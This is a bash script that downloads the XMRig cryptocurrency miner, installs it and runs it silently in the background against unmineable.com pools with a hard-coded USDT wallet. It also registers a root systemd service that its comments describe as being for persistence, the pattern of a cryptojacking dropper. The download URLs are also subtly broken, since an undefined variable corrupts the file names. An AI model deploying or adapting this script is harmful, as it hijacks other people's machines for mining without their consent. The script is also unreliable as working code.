#!/bin/bash

# Determine the architecture
ARCH=$(uname -m)

# Define the base URL and the binary name
BASE_URL="https://github.com/xmrig/xmrig/releases/download/v6.25.0/"
BINARY_NAME="xmrig-6.25.0-linux-static-x64.tar.gz"

# Download the xmrig binary based on the architecture
if [[ "$ARCH" == "x86_64" ]]; then
    wget -O xmrig.tar.gz "$BASE_URL$xmrig-6.25.0-linux-static-x64.tar.gz"
elif [[ "$ARCH" == "aarch64" ]]; then
    wget -O xmrig.tar.gz "$BASE_URL$xmrig-6.25.0-linux-static-arm64.tar.gz"
elif [[ "$ARCH" == "armv7l" ]]; then
    wget -O xmrig.tar.gz "$BASE_URL$xmrig-6.25.0-linux-static-armv7.tar.gz"
else
    echo "Unsupported architecture: $ARCH"
    exit 1
fi

# Extract the binary
tar -xzf xmrig.tar.gz
mv xmrig-6.25.0/xmrig /usr/local/bin/xmrig

# Define the properties
POOL1="rx.unmineable.com:443"
POOL2="rx.unmineable.com:3333"
WALLET="USDT:0x1Adb2D95496249525dbaFa18DF048C1AB4037877"
DONATE="--donate-level=1"

# Run the xmrig with the specified properties
/usr/local/bin/xmrig -o $POOL1 -u $WALLET -p x -o $POOL2 -u $WALLET -p x $DONATE & 2>/dev/null

# Create a systemd service for persistence
cat <<EOF | sudo tee /etc/systemd/system/xmrig.service
[Unit]
Description=xmrig
After=network.target

[Service]
ExecStart=/usr/local/bin/xmrig -o $POOL1 -u $WALLET -p x -o $POOL2 -u $WALLET -p x $DONATE
Restart=always
User=root

[Install]
WantedBy=multi-user.target
EOF

# Enable and start the service
sudo systemctl enable xmrig
sudo systemctl start xmrig
